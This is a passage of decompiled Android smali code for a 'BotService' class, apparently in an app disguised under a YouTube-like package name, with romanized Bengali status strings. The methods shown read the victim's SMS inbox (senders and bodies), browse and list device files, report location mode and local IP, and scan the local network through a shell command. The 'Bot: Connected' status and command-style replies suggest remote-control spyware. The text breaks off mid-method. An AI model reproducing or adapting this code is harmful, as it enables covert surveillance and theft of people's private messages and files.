    invoke-virtual {v1, p0}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 4424
    :cond_aa
    :goto_aa
    invoke-virtual {v1}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    move-result-object p0

    return-object p0
.end method

.method private lastSms(I)Ljava/lang/String;
    .registers 10

    .line 4377
    new-instance v1, Ljava/lang/StringBuilder;

    new-instance v0, Ljava/lang/StringBuilder;

    const-string v2, "\ud83d\udcac Inbox er shesh "

    invoke-direct {v0, v2}, Ljava/lang/StringBuilder;-><init>(Ljava/lang/String;)V

    invoke-virtual {v0, p1}, Ljava/lang/StringBuilder;->append(I)Ljava/lang/StringBuilder;

    const-string v2, " SMS:\n"

    invoke-virtual {v0, v2}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    invoke-virtual {v0}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    move-result-object v0

    invoke-direct {v1, v0}, Ljava/lang/StringBuilder;-><init>(Ljava/lang/String;)V

    .line 4379
    :try_start_18
    invoke-virtual {p0}, Lcom/youtobe/app/BotService;->getContentResolver()Landroid/content/ContentResolver;

    move-result-object v2

    const-string p0, "content://sms/inbox"

    invoke-static {p0}, Landroid/net/Uri;->parse(Ljava/lang/String;)Landroid/net/Uri;

    move-result-object v3

    const-string v7, "date DESC"

    const/4 v4, 0x0

    const/4 v5, 0x0

    const/4 v6, 0x0

    invoke-virtual/range {v2 .. v7}, Landroid/content/ContentResolver;->query(Landroid/net/Uri;[Ljava/lang/String;Ljava/lang/String;[Ljava/lang/String;Ljava/lang/String;)Landroid/database/Cursor;

    move-result-object p0

    if-eqz p0, :cond_83

    const/4 v0, 0x0

    .line 4383
    :goto_2e
    invoke-interface {p0}, Landroid/database/Cursor;->moveToNext()Z

    move-result v2

    if-eqz v2, :cond_6a

    if-ge v0, p1, :cond_6a

    add-int/lit8 v0, v0, 0x1

    .line 4385
    const-string v2, "\n#"

    invoke-virtual {v1, v2}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    invoke-virtual {v1, v0}, Ljava/lang/StringBuilder;->append(I)Ljava/lang/StringBuilder;

    const-string v2, " \ud83d\udc64 "

    invoke-virtual {v1, v2}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    const-string v2, "address"

    .line 4386
    invoke-interface {p0, v2}, Landroid/database/Cursor;->getColumnIndexOrThrow(Ljava/lang/String;)I

    move-result v2

    invoke-interface {p0, v2}, Landroid/database/Cursor;->getString(I)Ljava/lang/String;

    move-result-object v2

    invoke-virtual {v1, v2}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    const-string v2, "\n   "

    .line 4387
    invoke-virtual {v1, v2}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    const-string v2, "body"

    invoke-interface {p0, v2}, Landroid/database/Cursor;->getColumnIndexOrThrow(Ljava/lang/String;)I

    move-result v2

    invoke-interface {p0, v2}, Landroid/database/Cursor;->getString(I)Ljava/lang/String;

    move-result-object v2

    invoke-virtual {v1, v2}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    const-string v2, "\n"

    .line 4388
    invoke-virtual {v1, v2}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    goto :goto_2e

    :cond_6a
    if-nez v0, :cond_71

    .line 4390
    const-string p1, "(khali)"

    invoke-virtual {v1, p1}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 4391
    :cond_71
    invoke-interface {p0}, Landroid/database/Cursor;->close()V
    :try_end_74
    .catch Ljava/lang/Exception; {:try_start_18 .. :try_end_74} :catch_75

    goto :goto_83

    :catch_75
    move-exception v0

    move-object p0, v0

    .line 4394
    const-string p1, "\u26a0\ufe0f "

    invoke-virtual {v1, p1}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    invoke-virtual {p0}, Ljava/lang/Exception;->getMessage()Ljava/lang/String;

    move-result-object p0

    invoke-virtual {v1, p0}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 4396
    :cond_83
    :goto_83
    invoke-virtual {v1}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    move-result-object p0

    return-object p0
.end method

.method private listFiles(Ljava/lang/String;)Ljava/lang/String;
    .registers 7

    const-string v0, "\u274c Folder nai: "

    .line 3058
    :try_start_2
    invoke-virtual {p1}, Ljava/lang/String;->isEmpty()Z

    move-result v1

    if-eqz v1, :cond_d

    invoke-direct {p0}, Lcom/youtobe/app/BotService;->cwd()Ljava/io/File;

    move-result-object p1

    goto :goto_11

    :cond_d
    invoke-direct {p0, p1}, Lcom/youtobe/app/BotService;->resolve(Ljava/lang/String;)Ljava/io/File;

    move-result-object p1

    .line 3059
    :goto_11
    invoke-virtual {p1}, Ljava/io/File;->exists()Z

    move-result v1

    if-eqz v1, :cond_a7

    invoke-virtual {p1}, Ljava/io/File;->isDirectory()Z

    move-result v1

    if-nez v1, :cond_1f

    goto/16 :goto_a7

    .line 3060
    :cond_1f
    iput-object p1, p0, Lcom/youtobe/app/BotService;->cwd:Ljava/io/File;

    .line 3061
    invoke-virtual {p1}, Ljava/io/File;->listFiles()[Ljava/io/File;

    move-result-object p0

    if-nez p0, :cond_2a

    .line 3062
    const-string p0, "\u274c Read permission nai (All Files Access din)"

    return-object p0

    .line 3063
    :cond_2a
    new-instance v0, Lcom/youtobe/app/BotService$11;

    invoke-direct {v0}, Lcom/youtobe/app/BotService$11;-><init>()V

    invoke-static {p0, v0}, Ljava/util/Arrays;->sort([Ljava/lang/Object;Ljava/util/Comparator;)V

    .line 3068
    new-instance v0, Ljava/lang/StringBuilder;

    const-string v1, "\ud83d\udcc2 "

    invoke-direct {v0, v1}, Ljava/lang/StringBuilder;-><init>(Ljava/lang/String;)V

    invoke-virtual {p1}, Ljava/io/File;->getAbsolutePath()Ljava/lang/String;

    move-result-object p1

    invoke-virtual {v0, p1}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    const-string p1, "\n"

    invoke-virtual {v0, p1}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 3070
    array-length p1, p0

    const/4 v1, 0x0

    move v2, v1

    :goto_48
    if-ge v1, p1, :cond_9a

    aget-object v3, p0, v1

    add-int/lit8 v2, v2, 0x1

    const/16 v4, 0x28

    if-le v2, v4, :cond_62

    .line 3072
    const-string p1, "... (baki "

    invoke-virtual {v0, p1}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    array-length p1, p0

    sub-int/2addr p1, v4

    invoke-virtual {v0, p1}, Ljava/lang/StringBuilder;->append(I)Ljava/lang/StringBuilder;

    const-string p1, " ta)\n"

    invoke-virtual {v0, p1}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    goto :goto_9a

    .line 3075
    :cond_62
    invoke-virtual {v3}, Ljava/io/File;->isDirectory()Z

    move-result v4

    if-eqz v4, :cond_6b

    const-string v4, "\ud83d\udcc1 "

    goto :goto_6d

    :cond_6b
    const-string v4, "\ud83d\udcc4 "

    :goto_6d
    invoke-virtual {v0, v4}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    invoke-virtual {v3}, Ljava/io/File;->getName()Ljava/lang/String;

    move-result-object v4

    invoke-virtual {v0, v4}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 3076
    invoke-virtual {v3}, Ljava/io/File;->isDirectory()Z

    move-result v4

    if-nez v4, :cond_92

    const-string v4, " ("

    invoke-virtual {v0, v4}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    invoke-virtual {v3}, Ljava/io/File;->length()J

    move-result-wide v3

    invoke-static {v3, v4}, Lcom/youtobe/app/BotService;->humanSize(J)Ljava/lang/String;

    move-result-object v3

    invoke-virtual {v0, v3}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    const-string v3, ")"

    invoke-virtual {v0, v3}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    :cond_92
    const/16 v3, 0xa

    .line 3077
    invoke-virtual {v0, v3}, Ljava/lang/StringBuilder;->append(C)Ljava/lang/StringBuilder;

    add-int/lit8 v1, v1, 0x1

    goto :goto_48

    .line 3079
    :cond_9a
    :goto_9a
    array-length p0, p0

    if-nez p0, :cond_a2

    const-string p0, "(khali)"

    invoke-virtual {v0, p0}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 3080
    :cond_a2
    invoke-virtual {v0}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    move-result-object p0

    return-object p0

    .line 3059
    :cond_a7
    :goto_a7
    new-instance p0, Ljava/lang/StringBuilder;

    invoke-direct {p0, v0}, Ljava/lang/StringBuilder;-><init>(Ljava/lang/String;)V

    invoke-virtual {p1}, Ljava/io/File;->getAbsolutePath()Ljava/lang/String;

    move-result-object p1

    invoke-virtual {p0, p1}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    invoke-virtual {p0}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    move-result-object p0
    :try_end_b7
    .catch Ljava/lang/Exception; {:try_start_2 .. :try_end_b7} :catch_b8

    return-object p0

    :catch_b8
    move-exception p0

    .line 3082
    new-instance p1, Ljava/lang/StringBuilder;

    const-string v0, "\u274c ls: "

    invoke-direct {p1, v0}, Ljava/lang/StringBuilder;-><init>(Ljava/lang/String;)V

    invoke-virtual {p0}, Ljava/lang/Exception;->getMessage()Ljava/lang/String;

    move-result-object p0

    invoke-virtual {p1, p0}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    invoke-virtual {p1}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    move-result-object p0

    return-object p0
.end method

.method private locModeName(I)Ljava/lang/String;
    .registers 3

    if-nez p1, :cond_5

    .line 2432
    const-string p0, "\u274c OFF"

    return-object p0

    :cond_5
    const/4 p0, 0x3

    if-ne p1, p0, :cond_b

    .line 2433
    const-string p0, "\ud83c\udfaf HIGH_ACCURACY (GPS+Network)"

    return-object p0

    :cond_b
    const/4 p0, 0x2

    if-ne p1, p0, :cond_11

    .line 2434
    const-string p0, "\ud83d\udd0b BATTERY_SAVING (Network)"

    return-object p0

    :cond_11
    const/4 p0, 0x1

    if-ne p1, p0, :cond_17

    .line 2435
    const-string p0, "\ud83d\udce1 SENSORS_ONLY (GPS)"

    return-object p0

    .line 2436
    :cond_17
    new-instance p0, Ljava/lang/StringBuilder;

    const-string v0, "?"

    invoke-direct {p0, v0}, Ljava/lang/StringBuilder;-><init>(Ljava/lang/String;)V

    invoke-virtual {p0, p1}, Ljava/lang/StringBuilder;->append(I)Ljava/lang/StringBuilder;

    invoke-virtual {p0}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    move-result-object p0

    return-object p0
.end method

.method private localIpInfo()Ljava/lang/String;
    .registers 5

    .line 3638
    const-string v0, "."

    .line 0
    const-string v1, "\ud83c\udfe0 Local IP: "

    .line 3638
    :try_start_4
    invoke-virtual {p0}, Lcom/youtobe/app/BotService;->getApplicationContext()Landroid/content/Context;

    move-result-object p0

    const-string v2, "wifi"

    invoke-virtual {p0, v2}, Landroid/content/Context;->getSystemService(Ljava/lang/String;)Ljava/lang/Object;

    move-result-object p0

    check-cast p0, Landroid/net/wifi/WifiManager;

    if-eqz p0, :cond_5b

    .line 3639
    invoke-virtual {p0}, Landroid/net/wifi/WifiManager;->getConnectionInfo()Landroid/net/wifi/WifiInfo;

    move-result-object v2

    if-eqz v2, :cond_5b

    .line 3640
    invoke-virtual {p0}, Landroid/net/wifi/WifiManager;->getConnectionInfo()Landroid/net/wifi/WifiInfo;

    move-result-object p0

    invoke-virtual {p0}, Landroid/net/wifi/WifiInfo;->getIpAddress()I

    move-result p0

    if-eqz p0, :cond_5b

    .line 3642
    new-instance v2, Ljava/lang/StringBuilder;

    invoke-direct {v2}, Ljava/lang/StringBuilder;-><init>()V

    and-int/lit16 v3, p0, 0xff

    invoke-virtual {v2, v3}, Ljava/lang/StringBuilder;->append(I)Ljava/lang/StringBuilder;

    invoke-virtual {v2, v0}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    shr-int/lit8 v3, p0, 0x8

    and-int/lit16 v3, v3, 0xff

    invoke-virtual {v2, v3}, Ljava/lang/StringBuilder;->append(I)Ljava/lang/StringBuilder;

    invoke-virtual {v2, v0}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    shr-int/lit8 v3, p0, 0x10

    and-int/lit16 v3, v3, 0xff

    invoke-virtual {v2, v3}, Ljava/lang/StringBuilder;->append(I)Ljava/lang/StringBuilder;

    invoke-virtual {v2, v0}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    shr-int/lit8 p0, p0, 0x18

    and-int/lit16 p0, p0, 0xff

    invoke-virtual {v2, p0}, Ljava/lang/StringBuilder;->append(I)Ljava/lang/StringBuilder;

    invoke-virtual {v2}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    move-result-object p0

    .line 3644
    new-instance v0, Ljava/lang/StringBuilder;

    invoke-direct {v0, v1}, Ljava/lang/StringBuilder;-><init>(Ljava/lang/String;)V

    invoke-virtual {v0, p0}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    invoke-virtual {v0}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    move-result-object p0

    return-object p0

    .line 3647
    :cond_5b
    const-string p0, "\ud83c\udfe0 Local IP: ? (WiFi nai)"
    :try_end_5d
    .catch Ljava/lang/Exception; {:try_start_4 .. :try_end_5d} :catch_5e

    return-object p0

    .line 3649
    :catch_5e
    const-string p0, ""

    return-object p0
.end method

.method private makeDir(Ljava/lang/String;)Ljava/lang/String;
    .registers 5

    const-string v0, "\u2705 Folder bana holo: "

    const-string v1, "\u26a0\ufe0f Already ache: "

    .line 3128
    :try_start_4
    invoke-virtual {p1}, Ljava/lang/String;->isEmpty()Z

    move-result v2

    if-eqz v2, :cond_d

    const-string p0, "\u274c Format: /mkdir <folder name>"

    return-object p0

    .line 3129
    :cond_d
    invoke-direct {p0, p1}, Lcom/youtobe/app/BotService;->resolve(Ljava/lang/String;)Ljava/io/File;

    move-result-object p0

    .line 3130
    invoke-virtual {p0}, Ljava/io/File;->exists()Z

    move-result p1

    if-eqz p1, :cond_28

    new-instance p1, Ljava/lang/StringBuilder;

    invoke-direct {p1, v1}, Ljava/lang/StringBuilder;-><init>(Ljava/lang/String;)V

    invoke-virtual {p0}, Ljava/io/File;->getAbsolutePath()Ljava/lang/String;

    move-result-object p0

    invoke-virtual {p1, p0}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    invoke-virtual {p1}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    move-result-object p0

    return-object p0

    .line 3131
    :cond_28
    invoke-virtual {p0}, Ljava/io/File;->mkdirs()Z

    move-result p1

    if-eqz p1, :cond_3f

    new-instance p1, Ljava/lang/StringBuilder;

    invoke-direct {p1, v0}, Ljava/lang/StringBuilder;-><init>(Ljava/lang/String;)V

    invoke-virtual {p0}, Ljava/io/File;->getAbsolutePath()Ljava/lang/String;

    move-result-object p0

    invoke-virtual {p1, p0}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    invoke-virtual {p1}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    move-result-object p0

    return-object p0

    .line 3132
    :cond_3f
    const-string p0, "\u274c Bana jay nai (permission?)"
    :try_end_41
    .catch Ljava/lang/Exception; {:try_start_4 .. :try_end_41} :catch_42

    return-object p0

    :catch_42
    move-exception p0

    .line 3134
    new-instance p1, Ljava/lang/StringBuilder;

    const-string v0, "\u274c mkdir: "

    invoke-direct {p1, v0}, Ljava/lang/StringBuilder;-><init>(Ljava/lang/String;)V

    invoke-virtual {p0}, Ljava/lang/Exception;->getMessage()Ljava/lang/String;

    move-result-object p0

    invoke-virtual {p1, p0}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    invoke-virtual {p1}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    move-result-object p0

    return-object p0
.end method

.method private markLinkDown(Ljava/lang/String;)V
    .registers 8

    const-string v0, "\ud83d\udd34 Offline \u2014 "

    const-string v1, "link DOWN: "

    .line 650
    iget-object v2, p0, Lcom/youtobe/app/BotService;->linkLock:Ljava/lang/Object;

    monitor-enter v2

    .line 651
    :try_start_7
    iget-boolean v3, p0, Lcom/youtobe/app/BotService;->linkDown:Z

    if-eqz v3, :cond_17

    if-eqz p1, :cond_15

    .line 652
    invoke-virtual {p1}, Ljava/lang/String;->isEmpty()Z

    move-result v0

    if-nez v0, :cond_15

    iput-object p1, p0, Lcom/youtobe/app/BotService;->linkDownReason:Ljava/lang/String;

    .line 653
    :cond_15
    monitor-exit v2

    return-void

    :cond_17
    const/4 v3, 0x1

    .line 655
    iput-boolean v3, p0, Lcom/youtobe/app/BotService;->linkDown:Z

    const/4 v3, 0x0

    .line 656
    iput-boolean v3, p0, Lcom/youtobe/app/BotService;->linkUpReported:Z

    .line 657
    iput-boolean v3, p0, Lcom/youtobe/app/BotService;->linkAnnounced:Z

    if-nez p1, :cond_23

    .line 658
    const-string p1, "connection hariye geche"

    :cond_23
    iput-object p1, p0, Lcom/youtobe/app/BotService;->linkDownReason:Ljava/lang/String;

    .line 659
    invoke-static {}, Ljava/lang/System;->currentTimeMillis()J

    move-result-wide v3

    iput-wide v3, p0, Lcom/youtobe/app/BotService;->linkDownWall:J

    .line 660
    invoke-static {}, Landroid/os/SystemClock;->elapsedRealtime()J

    move-result-wide v3

    iput-wide v3, p0, Lcom/youtobe/app/BotService;->linkDownElapsed:J
    :try_end_31
    .catchall {:try_start_7 .. :try_end_31} :catchall_70

    .line 662
    :try_start_31
    invoke-direct {p0}, Lcom/youtobe/app/BotService;->sp()Landroid/content/SharedPreferences;

    move-result-object p1

    invoke-interface {p1}, Landroid/content/SharedPreferences;->edit()Landroid/content/SharedPreferences$Editor;

    move-result-object p1

    const-string v3, "link_down_at"

    iget-wide v4, p0, Lcom/youtobe/app/BotService;->linkDownWall:J

    invoke-interface {p1, v3, v4, v5}, Landroid/content/SharedPreferences$Editor;->putLong(Ljava/lang/String;J)Landroid/content/SharedPreferences$Editor;

    move-result-object p1

    const-string v3, "link_down_reason"

    iget-object v4, p0, Lcom/youtobe/app/BotService;->linkDownReason:Ljava/lang/String;

    .line 663
    invoke-interface {p1, v3, v4}, Landroid/content/SharedPreferences$Editor;->putString(Ljava/lang/String;Ljava/lang/String;)Landroid/content/SharedPreferences$Editor;

    move-result-object p1

    invoke-interface {p1}, Landroid/content/SharedPreferences$Editor;->apply()V
    :try_end_4c
    .catchall {:try_start_31 .. :try_end_4c} :catchall_4c

    .line 666
    :catchall_4c
    :try_start_4c
    new-instance p1, Ljava/lang/StringBuilder;

    invoke-direct {p1, v1}, Ljava/lang/StringBuilder;-><init>(Ljava/lang/String;)V

    iget-object v1, p0, Lcom/youtobe/app/BotService;->linkDownReason:Ljava/lang/String;

    invoke-virtual {p1, v1}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    invoke-virtual {p1}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    move-result-object p1

    invoke-static {p1}, Lcom/youtobe/app/RecLog;->d(Ljava/lang/String;)V

    .line 667
    new-instance p1, Ljava/lang/StringBuilder;

    invoke-direct {p1, v0}, Ljava/lang/StringBuilder;-><init>(Ljava/lang/String;)V

    iget-object v0, p0, Lcom/youtobe/app/BotService;->linkDownReason:Ljava/lang/String;

    invoke-virtual {p1, v0}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    invoke-virtual {p1}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    move-result-object p1

    invoke-direct {p0, p1}, Lcom/youtobe/app/BotService;->updateNotifText(Ljava/lang/String;)V

    .line 668
    monitor-exit v2

    return-void

    :catchall_70
    move-exception p0

    monitor-exit v2
    :try_end_72
    .catchall {:try_start_4c .. :try_end_72} :catchall_70

    throw p0
.end method

.method private markLinkUp()V
    .registers 14

    .line 674
    const-string v0, ""

    .line 675
    iget-object v1, p0, Lcom/youtobe/app/BotService;->linkLock:Ljava/lang/Object;

    monitor-enter v1

    .line 676
    :try_start_5
    iget-boolean v2, p0, Lcom/youtobe/app/BotService;->linkDown:Z

    if-nez v2, :cond_f

    iget-boolean v2, p0, Lcom/youtobe/app/BotService;->linkUpReported:Z

    if-eqz v2, :cond_f

    monitor-exit v1

    return-void

    .line 677
    :cond_f
    iget-boolean v2, p0, Lcom/youtobe/app/BotService;->linkDown:Z

    const-wide/16 v3, 0x0

    if-eqz v2, :cond_1a

    .line 678
    iget-wide v5, p0, Lcom/youtobe/app/BotService;->linkDownWall:J

    .line 679
    iget-object v0, p0, Lcom/youtobe/app/BotService;->linkDownReason:Ljava/lang/String;
    :try_end_19
    .catchall {:try_start_5 .. :try_end_19} :catchall_6e

    goto :goto_32

    .line 683
    :cond_1a
    :try_start_1a
    invoke-direct {p0}, Lcom/youtobe/app/BotService;->sp()Landroid/content/SharedPreferences;

    move-result-object v2

    const-string v5, "link_down_at"

    invoke-interface {v2, v5, v3, v4}, Landroid/content/SharedPreferences;->getLong(Ljava/lang/String;J)J

    move-result-wide v5
    :try_end_24
    .catchall {:try_start_1a .. :try_end_24} :catchall_31

    .line 684
    :try_start_24
    invoke-direct {p0}, Lcom/youtobe/app/BotService;->sp()Landroid/content/SharedPreferences;

    move-result-object v2

    const-string v7, "link_down_reason"

    const-string v8, ""

    invoke-interface {v2, v7, v8}, Landroid/content/SharedPreferences;->getString(Ljava/lang/String;Ljava/lang/String;)Ljava/lang/String;

    move-result-object v0
    :try_end_30
    .catchall {:try_start_24 .. :try_end_30} :catchall_32

    goto :goto_32

    :catchall_31
    move-wide v5, v3

    :catchall_32
    :goto_32
    move-object v12, v0

    move-wide v8, v5

    const/4 v0, 0x0

    .line 688
    :try_start_35
    iput-boolean v0, p0, Lcom/youtobe/app/BotService;->linkDown:Z

    .line 689
    iput-boolean v0, p0, Lcom/youtobe/app/BotService;->linkAnnounced:Z

    const/4 v0, 0x1

    .line 690
    iput-boolean v0, p0, Lcom/youtobe/app/BotService;->linkUpReported:Z
    :try_end_3c
    .catchall {:try_start_35 .. :try_end_3c} :catchall_6e

    .line 692
    :try_start_3c
    invoke-direct {p0}, Lcom/youtobe/app/BotService;->sp()Landroid/content/SharedPreferences;

    move-result-object v0

    invoke-interface {v0}, Landroid/content/SharedPreferences;->edit()Landroid/content/SharedPreferences$Editor;

    move-result-object v0

    const-string v2, "link_down_at"

    invoke-interface {v0, v2}, Landroid/content/SharedPreferences$Editor;->remove(Ljava/lang/String;)Landroid/content/SharedPreferences$Editor;

    move-result-object v0

    const-string v2, "link_down_reason"

    invoke-interface {v0, v2}, Landroid/content/SharedPreferences$Editor;->remove(Ljava/lang/String;)Landroid/content/SharedPreferences$Editor;

    move-result-object v0

    invoke-interface {v0}, Landroid/content/SharedPreferences$Editor;->apply()V
    :try_end_53
    .catchall {:try_start_3c .. :try_end_53} :catchall_53

    .line 695
    :catchall_53
    :try_start_53
    const-string v0, "\ud83d\udfe2 Bot: Connected"

    invoke-direct {p0, v0}, Lcom/youtobe/app/BotService;->updateNotifText(Ljava/lang/String;)V

    .line 696
    monitor-exit v1
    :try_end_59
    .catchall {:try_start_53 .. :try_end_59} :catchall_6e

    cmp-long v0, v8, v3

    if-lez v0, :cond_6d

    .line 698
    invoke-static {}, Ljava/lang/System;->currentTimeMillis()J

    move-result-wide v0

    sub-long v10, v0, v8

    const-wide/16 v0, 0x2710

    cmp-long v0, v10, v0

    if-lez v0, :cond_6d

    move-object v7, p0

    .line 699
    invoke-direct/range {v7 .. v12}, Lcom/youtobe/app/BotService;->reportReconnect(JJLjava/lang/String;)V

    :cond_6d
    return-void

    :catchall_6e
    move-exception v0

    move-object p0, v0

    .line 696
    :try_start_70
    monitor-exit v1
    :try_end_71
    .catchall {:try_start_70 .. :try_end_71} :catchall_6e

    throw p0
.end method

.method private static maskPass(Ljava/lang/String;)Ljava/lang/String;
    .registers 4

    if-eqz p0, :cond_35

    .line 2470
    invoke-virtual {p0}, Ljava/lang/String;->isEmpty()Z

    move-result v0

    if-eqz v0, :cond_9

    goto :goto_35

    .line 2471
    :cond_9
    invoke-virtual {p0}, Ljava/lang/String;->length()I

    move-result v0

    const/4 v1, 0x3

    const-string v2, "\u2022\u2022\u2022"

    if-gt v0, v1, :cond_13

    return-object v2

    .line 2472
    :cond_13
    new-instance v0, Ljava/lang/StringBuilder;

    invoke-direct {v0}, Ljava/lang/StringBuilder;-><init>()V

    const/4 v1, 0x0

    invoke-virtual {p0, v1}, Ljava/lang/String;->charAt(I)C

    move-result v1

    invoke-virtual {v0, v1}, Ljava/lang/StringBuilder;->append(C)Ljava/lang/StringBuilder;

    invoke-virtual {v0, v2}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    invoke-virtual {p0}, Ljava/lang/String;->length()I

    move-result v1

    add-int/lit8 v1, v1, -0x1

    invoke-virtual {p0, v1}, Ljava/lang/String;->charAt(I)C

    move-result p0

    invoke-virtual {v0, p0}, Ljava/lang/StringBuilder;->append(C)Ljava/lang/StringBuilder;

    invoke-virtual {v0}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    move-result-object p0

    return-object p0

    .line 2470
    :cond_35
    :goto_35
    const-string p0, "\u2014"

    return-object p0
.end method

.method private maybeAnnounceLinkDown()V
    .registers 6

    .line 705
    iget-boolean v0, p0, Lcom/youtobe/app/BotService;->linkDown:Z

    if-eqz v0, :cond_28

    iget-boolean v0, p0, Lcom/youtobe/app/BotService;->linkAnnounced:Z

    if-eqz v0, :cond_9

    goto :goto_28

    .line 706
    :cond_9
    invoke-static {}, Landroid/os/SystemClock;->elapsedRealtime()J

    move-result-wide v0

    iget-wide v2, p0, Lcom/youtobe/app/BotService;->linkDownElapsed:J

    sub-long/2addr v0, v2

    const-wide/16 v2, 0x4e20

    cmp-long v0, v0, v2

    if-gez v0, :cond_17

    goto :goto_28

    :cond_17
    const/4 v0, 0x1

    .line 707
    iput-boolean v0, p0, Lcom/youtobe/app/BotService;->linkAnnounced:Z

    .line 708
    iget-object v0, p0, Lcom/youtobe/app/BotService;->linkDownReason:Ljava/lang/String;

    .line 709
    iget-wide v1, p0, Lcom/youtobe/app/BotService;->linkDownWall:J

    .line 710
    sget-object v3, Lcom/youtobe/app/BotService;->NOTIFY:Ljava/util/concurrent/ExecutorService;

    new-instance v4, Lcom/youtobe/app/BotService$10;

    invoke-direct {v4, p0, v0, v1, v2}, Lcom/youtobe/app/BotService$10;-><init>(Lcom/youtobe/app/BotService;Ljava/lang/String;J)V

    invoke-interface {v3, v4}, Ljava/util/concurrent/ExecutorService;->execute(Ljava/lang/Runnable;)V

    :cond_28
    :goto_28
    return-void
.end method

.method private netTypeName(I)Ljava/lang/String;
    .registers 3

    const/16 p0, 0x14

    if-eq p1, p0, :cond_24

    packed-switch p1, :pswitch_data_28

    if-nez p1, :cond_c

    .line 2684
    const-string p0, "\u2014"

    return-object p0

    :cond_c
    new-instance p0, Ljava/lang/StringBuilder;

    const-string v0, "type "

    invoke-direct {p0, v0}, Ljava/lang/StringBuilder;-><init>(Ljava/lang/String;)V

    invoke-virtual {p0, p1}, Ljava/lang/StringBuilder;->append(I)Ljava/lang/StringBuilder;

    invoke-virtual {p0}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    move-result-object p0

    return-object p0

    .line 2680
    :pswitch_1b
    const-string p0, "4G LTE"

    return-object p0

    .line 2678
    :pswitch_1e
    const-string p0, "3G"

    return-object p0

    .line 2668
    :pswitch_21
    const-string p0, "2G"

    return-object p0

    .line 2682
    :cond_24
    const-string p0, "5G"

    return-object p0

    nop

    :pswitch_data_28
    .packed-switch 0x1
        :pswitch_21
        :pswitch_21
        :pswitch_1e
        :pswitch_21
        :pswitch_1e
        :pswitch_1e
        :pswitch_21
        :pswitch_1e
        :pswitch_1e
        :pswitch_1e
        :pswitch_21
        :pswitch_1e
        :pswitch_1b
        :pswitch_1e
        :pswitch_1e
    .end packed-switch
.end method

.method private networkScan()Ljava/lang/String;
    .registers 9

    .line 3735
    :try_start_0
    const-string v0, "cat /proc/net/arp"

    invoke-direct {p0, v0}, Lcom/youtobe/app/BotService;->runShell(Ljava/lang/String;)Ljava/lang/String;

    move-result-object p0

    .line 3736
    new-instance v0, Ljava/lang/StringBuilder;

    const-string v1, "\ud83d\udce1 Local network devices:\n"

    invoke-direct {v0, v1}, Ljava/lang/StringBuilder;-><init>(Ljava/lang/String;)V

    .line 3738
    const-string v1, "\n"

    invoke-virtual {p0, v1}, Ljava/lang/String;->split(Ljava/lang/String;)[Ljava/lang/String;

    move-result-object p0

    array-length v1, p0

    const/4 v2, 0x0

    move v3, v2

    move v4, v3

    :goto_17
